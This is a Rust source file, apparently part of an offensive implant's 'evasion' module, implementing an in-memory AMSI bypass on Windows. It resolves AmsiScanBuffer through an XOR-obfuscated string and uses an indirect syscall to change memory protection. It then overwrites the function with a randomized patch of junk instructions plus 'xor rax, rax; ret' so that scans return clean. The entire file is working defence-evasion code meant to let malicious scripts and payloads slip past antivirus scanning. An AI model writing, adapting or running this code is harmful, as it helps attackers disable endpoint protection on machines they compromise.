use crate::evasion::{api, syscalls};
use windows_sys::Win32::System::Memory::PAGE_EXECUTE_READWRITE;
use rand::Rng;

pub fn patch_amsi() -> bool {
    unsafe {
        let h_amsi = api::get_amsi_base();
        if h_amsi.is_null() { return false; }

        let amsi_scan_name = crate::xor_str!("AmsiScanBuffer", 0xDE).decrypt(0xDE);
        let amsi_scan_ptr = api::get_proc_address_manual(h_amsi, &amsi_scan_name);
        if amsi_scan_ptr.is_none() { 
            crate::trace("[!] AMSI Patch failed: AmsiScanBuffer not found.");
            return false; 
        }

        let address = amsi_scan_ptr.unwrap() as *mut u8;
        let patch = generate_dynamic_amsi_patch();
        let mut size = patch.len();

        let mut old_protect = 0;
        let status = syscalls::indirect_syscall_protect(&mut (address as usize), &mut size, PAGE_EXECUTE_READWRITE, &mut old_protect);
        
        if status != 0 { 
            crate::trace(&format!("[!] AMSI Patch failed: indirect VirtualProtect returned {}", status));
            return false; 
        }

        // Safety verification: only copy if we likely have access
        std::ptr::copy_nonoverlapping(patch.as_ptr(), address, size);
        crate::trace("[+] AMSI Patch applied successfully.");
        
        shortcut_protect(address, size, old_protect);
        true
    }
}

unsafe fn shortcut_protect(addr: *mut u8, mut size: usize, prot: u32) {
    let mut old = 0;
    let _ = syscalls::indirect_syscall_protect(&mut (addr as usize), &mut size, prot, &mut old);
}

fn generate_dynamic_amsi_patch() -> Vec<u8> {
    let mut rng = rand::thread_rng();
    let mut patch = Vec::new();
    
    // Add randomized garbage instructions
    let junk_count = rng.gen_range(3..8);
    for _ in 0..junk_count {
        match rng.gen_range(0..4) {
            0 => patch.push(0x90), // nop
            1 => patch.extend_from_slice(&[0x48, 0x89, 0xDB]), // mov rbx, rbx
            2 => patch.extend_from_slice(&[0x48, 0x31, 0xC0]), // xor rax, rax
            3 => patch.push(0x90), // Just nop for now to keep it safe, but could be others
            _ => unreachable!(),
        }
    }
    
    // Core payload: xor rax, rax; ret (returns AMSI_RESULT_CLEAN)
    patch.extend_from_slice(&[0x48, 0x31, 0xC0, 0xC3]);
    
    // Trailing garbage
    let trailing_count = rng.gen_range(2..5);
    for _ in 0..trailing_count {
        patch.push(0x90);
    }
    
    patch
}
